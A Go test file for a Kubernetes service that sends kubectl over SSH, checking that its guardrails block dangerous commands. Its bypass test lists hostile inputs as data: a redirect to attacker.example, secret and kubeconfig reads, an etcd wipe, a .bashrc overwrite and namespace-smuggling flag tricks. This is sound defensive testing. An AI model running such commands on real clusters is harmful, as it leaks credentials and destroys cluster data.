package k8s

import (
	"context"
	"strings"
	"testing"
)

type fakeSSHRunner struct {
	lastHost string
	lastCmd  string
	handler  func(hostID, command string) (string, error)
}

func (f *fakeSSHRunner) RunRemoteCommand(_ context.Context, hostID, command string) (string, string, error) {
	f.lastHost = hostID
	f.lastCmd = command
	if f.handler != nil {
		out, err := f.handler(hostID, command)
		return out, "", err
	}
	return "", "", nil
}

func TestSSHTransportNodesAndCreateNamespace(t *testing.T) {
	runner := &fakeSSHRunner{
		handler: func(hostID, command string) (string, error) {
			switch {
			case strings.Contains(command, "'get' 'nodes' '-o' 'json'"):
				return `{"items":[{"metadata":{"name":"k8s-prod-master-1","labels":{"node-role.kubernetes.io/control-plane":""},"creationTimestamp":"2026-01-01T00:00:00Z"},"status":{"conditions":[{"type":"Ready","status":"True"}],"addresses":[{"type":"InternalIP","address":"10.1.0.5"}],"nodeInfo":{"kubeletVersion":"v1.36.7","osImage":"Ubuntu 26.04.1 LTS","kernelVersion":"7.0.0","containerRuntimeVersion":"containerd://2.2.2"}}}]}`, nil
			case strings.Contains(command, "'create' 'namespace' 'sandbox'"):
				return "namespace/sandbox created\n", nil
			case strings.Contains(command, "'label' 'namespace' 'sandbox'"):
				return "namespace/sandbox labeled\n", nil
			default:
				return "ok\n", nil
			}
		},
	}

	svc := NewService()
	svc.SetSSHRunner(runner, func(hostID string) (string, bool) {
		if hostID == "ssh-k8s-node-1" {
			return "k8s-prod-master-1", true
		}
		return "", false
	})

	if err := svc.SetTransportSSH("unknown-host"); err == nil {
		t.Fatal("expected error for unknown SSH host")
	}
	if err := svc.SetTransportSSH("ssh-k8s-node-1"); err != nil {
		t.Fatalf("SetTransportSSH failed: %v", err)
	}

	mode, hostID, hostName := svc.Transport()
	if mode != "ssh" || hostID != "ssh-k8s-node-1" || hostName != "k8s-prod-master-1" {
		t.Fatalf("unexpected transport: %s %s %s", mode, hostID, hostName)
	}

	nodes, err := svc.Nodes(context.Background(), "")
	if err != nil {
		t.Fatalf("Nodes failed: %v", err)
	}
	if len(nodes) != 1 || nodes[0].Name != "k8s-prod-master-1" || nodes[0].Status != "Ready" || nodes[0].InternalIP != "10.1.0.5" {
		t.Fatalf("unexpected nodes: %+v", nodes)
	}

	out, err := svc.CreateNamespace(context.Background(), "sandbox", map[string]string{"purpose": "testing"})
	if err != nil {
		t.Fatalf("CreateNamespace failed: %v", err)
	}
	if !strings.Contains(out, "sandbox") {
		t.Fatalf("expected namespace output, got %q", out)
	}

	// Verify WithSSHHost does not mutate global local transport
	if err := svc.SetTransportSSH(""); err != nil {
		t.Fatalf("reset to local failed: %v", err)
	}
	scoped := svc.WithSSHHost("ssh-k8s-node-1")
	if m, _, _ := svc.Transport(); m != "local" {
		t.Fatalf("expected global transport local, got %s", m)
	}
	if m, id, _ := scoped.Transport(); m != "ssh" || id != "ssh-k8s-node-1" {
		t.Fatalf("expected scoped transport ssh, got %s %s", m, id)
	}
}

func TestRunCommandGuardrails(t *testing.T) {
	runner := &fakeSSHRunner{
		handler: func(hostID, command string) (string, error) {
			return "pod/test-nginx created\n", nil
		},
	}
	svc := NewService()
	svc.SetSSHRunner(runner, func(hostID string) (string, bool) { return "k8s-prod-master-1", true })
	_ = svc.SetTransportSSH("ssh-k8s-node-1")

	// Allowed in sandbox
	res, err := svc.RunCommand(context.Background(), "kubectl get pods -n sandbox", "sandbox")
	if err != nil || !res.OK {
		t.Fatalf("expected allowed command to succeed, err=%v res=%+v", err, res)
	}
	if runner.lastHost != "ssh-k8s-node-1" || !strings.Contains(runner.lastCmd, "kubectl 'get' 'pods' '-n' 'sandbox'") {
		t.Fatalf("unexpected ssh command: host=%s cmd=%s", runner.lastHost, runner.lastCmd)
	}

	// Blocked: secrets
	if _, err := svc.RunCommand(context.Background(), "get secrets -n sandbox", "sandbox"); err == nil {
		t.Fatal("expected secrets access to be blocked")
	}

	// Blocked: mutating default protected system namespace "default"
	if _, err := svc.RunCommand(context.Background(), "delete pod api-123 -n default", "sandbox"); err == nil {
		t.Fatal("expected delete in default protected namespace 'default' to be blocked")
	}

	// Allowed by default: non-system namespace "prod" unless explicitly configured
	if _, err := svc.RunCommand(context.Background(), "delete pod api-123 -n prod", "sandbox"); err != nil {
		t.Fatalf("expected non-system namespace 'prod' to be allowed when not configured as protected, got err=%v", err)
	}

	// Blocked: mutating user-configured protected namespace "prod"
	if _, err := svc.RunCommandWithProtected(context.Background(), "delete pod api-123 -n prod", "sandbox", []string{"prod"}); err == nil {
		t.Fatal("expected delete in configured protected namespace 'prod' to be blocked")
	}

	// Blocked: deleting protected system namespace
	if _, err := svc.RunCommand(context.Background(), "delete namespace kube-system", "sandbox"); err == nil {
		t.Fatal("expected deleting kube-system to be blocked")
	}
}

func TestRunCommandGuardrailBypasses(t *testing.T) {
	runner := &fakeSSHRunner{handler: func(string, string) (string, error) { return "ok\n", nil }}
	svc := NewService()
	svc.SetSSHRunner(runner, func(string) (string, bool) { return "h", true })
	_ = svc.SetTransportSSH("h")

	blocked := []struct{ cmd, defNS string }{
		{"-n kube-system delete pod coredns-1", "sandbox"}, // flag value before verb
		{"--namespace kube-system scale deploy/coredns --replicas=0", "sandbox"},
		{"delete pod coredns-1 -nkube-system", "sandbox"}, // attached shorthand
		{"delete pods --all -A", "sandbox"},               // all namespaces
		{"delete pod web-1", ""},                          // context namespace unknown
		{"exec -n kube-system etcd-0 -- rm -rf /var/lib/etcd", "sandbox"},
		{"cp kube-system/etcd-0:/etc/kubernetes/pki ./pki", "kube-system"},
		{"get secrets,pods -o yaml", "sandbox"},
		{"get secret.v1. db-creds -o yaml", "sandbox"},
		{"get --raw /api/v1/namespaces/sandbox/secrets", "sandbox"},
		{"set env deploy/web --from=secret/db-creds", "sandbox"},
		{"config view --raw", "sandbox"},
		{"get pods --server=https://attacker.example", "sandbox"},
		{"get pods -s https://attacker.example", "sandbox"},
		{"get pods --token stolen", "sandbox"},
		{"get pods --as=system:admin", "sandbox"},
		{"config set clusters.prod.server https://attacker.example", "sandbox"},
		{"delete pod coredns-1", "_all"},                     // no single namespace: kubectl would use the context's
		{"delete pod coredns-1", "kube-system;x"},            // invalid default namespace is never passed to kubectl
		{"view-secret db-creds", "sandbox"},                  // kubectl plugin
		{"-l get delete pods", "kube-system"},                // cobra reads "get" as the -l value
		{"--request-timeout 5s delete pod x", "kube-system"}, // verb hidden behind a flag value
		{"create token default -n sandbox", "sandbox"},
		{"create -o yaml token default", "sandbox"},
		{"delete ns sandbox kube-system", "sandbox"},
		{"delete namespace/kube-system", "sandbox"},
		{"delete ns --all", "sandbox"},
		{"auth -o can-i reconcile -f rbac.yaml", "kube-system"},
		{"--warnings-as-errors run auth can-i --image=busybox", "kube-system"},
		{"exec -itn kube-system etcd-0 -- sh", "sandbox"},                  // pflag: -i -t -n kube-system
		{"delete pod x -Rnkube-system", "sandbox"},                         // -R -n kube-system
		{"delete pods --all -RA", "sandbox"},                               // -R -A
		{"get pods -ws https://attacker.example", "sandbox"},               // -w -s
		{"logs -fs https://attacker.example web-1", "sandbox"},             // logs: -f is boolean
		{"get -- secrets", "sandbox"},                                      // args after -- are resources
		{"delete ns sandbox -- kube-system", "sandbox"},                    // deletes both namespaces
		{"delete ns -lkubernetes.io/metadata.name=kube-system", "sandbox"}, // attached selector
		{"delete ns --all=1", "sandbox"},                                   // ParseBool accepts 1/t/True
		// pflag gives "-n"/"--" to a preceding value flag, kubectl then targets kube-system.
		{"delete -n kube-system --cache-dir -n pod victim", "sandbox"},
		{"delete pod victim --cache-dir -- -n kube-system", "sandbox"},
		{"exec victim --cache-dir -- -n kube-system -- cat /etc/x", "sandbox"},
		{"delete --cache-dir --context ns kube-system", "sandbox"},
		{"get pods --cache-dir -- --server=https://attacker.example", "sandbox"},
		// Host files and credentials.
		{"get ns default -o go-template-file=/root/.kube/config", "sandbox"},
		{"get ns default -o jsonpath-file /root/.kube/config", "sandbox"},
		{"create configmap x --from-file=/root/.kube/config --dry-run=client -o yaml", "sandbox"},
		{"get pods --profile=cpu --profile-output=/home/u/.bashrc", "sandbox"},
		{"cp sandbox/web-1:/payload /home/u/.bashrc", "sandbox"},
		{"kustomize https://example.invalid/repo", "sandbox"},
		{"config view", "sandbox"},
		// Secret values without a secret token.
		{"set env pod/web-1 --list --resolve", "sandbox"},
		{"diff -f db.yaml --show-secrets", "sandbox"},
		{"get -f https://example.invalid/db-secret.yaml -o yaml", "sandbox"},
		{"get -f db.yaml -v=8", "sandbox"},
		{"describe sa default -v 9", "sandbox"},
		{"get pods --vmodule=*=8", "sandbox"},
		// Node-wide eviction and credential minting.
		{"drain node-1 --ignore-daemonsets", "sandbox"},
		{"taint node node-1 k=v:NoExecute", "sandbox"},
		{"certificate approve csr-1", "sandbox"},
	}
	for _, tc := range blocked {
		runner.lastCmd = ""
		if _, err := svc.RunCommand(context.Background(), tc.cmd, tc.defNS); err == nil {
			t.Errorf("expected %q (default ns %q) to be blocked", tc.cmd, tc.defNS)
		}
		if runner.lastCmd != "" {
			t.Errorf("blocked command %q reached kubectl: %s", tc.cmd, runner.lastCmd)
		}
	}

	allowed := []string{"get pods", "logs web-1 --tail=50", "exec web-1 -- ls -s /tmp", "delete pod web-1", "config get-contexts",
		"-n sandbox get pods", "--context dev get pods", "get secretproviderclass", "get pods -l app=delete", "get pod delete-me",
		"create namespace team-a", "get pods -A",
		"--match-server-version get pods", "apply -fnginx.yaml", "apply -fservice.yaml", "exec -it web-1 -- cat /etc/secrets/x",
		"get pods -oname", "delete pod web-1 --all-namespaces=false",
		"delete pod web-1 --force --grace-period=0 -n sandbox", "get pods --show-labels -n sandbox", "get pods -v=6",
		"run t --image=busybox --rm -i --restart=Never --command -- sleep 1", "logs -f web-1 -c app --tail=-1",
		"apply -f deploy.yaml", "get -f deploy.yaml", "get certificates -n cert-manager", "exec -it web-1 -c app -- sh"}
	for _, cmd := range allowed {
		if _, err := svc.RunCommand(context.Background(), cmd, "sandbox"); err != nil {
			t.Errorf("expected %q to be allowed in sandbox, got %v", cmd, err)
		}
	}
	// Read-only subcommands of mutating commands stay usable on protected namespaces.
	for _, cmd := range []string{"auth can-i delete pods -n kube-system", "rollout status deploy/coredns -n kube-system", "auth can-i create pods"} {
		if _, err := svc.RunCommand(context.Background(), cmd, ""); err != nil {
			t.Errorf("expected read-only %q to be allowed, got %v", cmd, err)
		}
	}

	// The validated default namespace must be the one kubectl actually targets.
	if _, err := svc.RunCommand(context.Background(), "delete pod web-1", "sandbox"); err != nil {
		t.Fatalf("delete in sandbox: %v", err)
	}
	if !strings.Contains(runner.lastCmd, "'--namespace=sandbox'") {
		t.Fatalf("expected default namespace to be passed to kubectl, got %s", runner.lastCmd)
	}
}
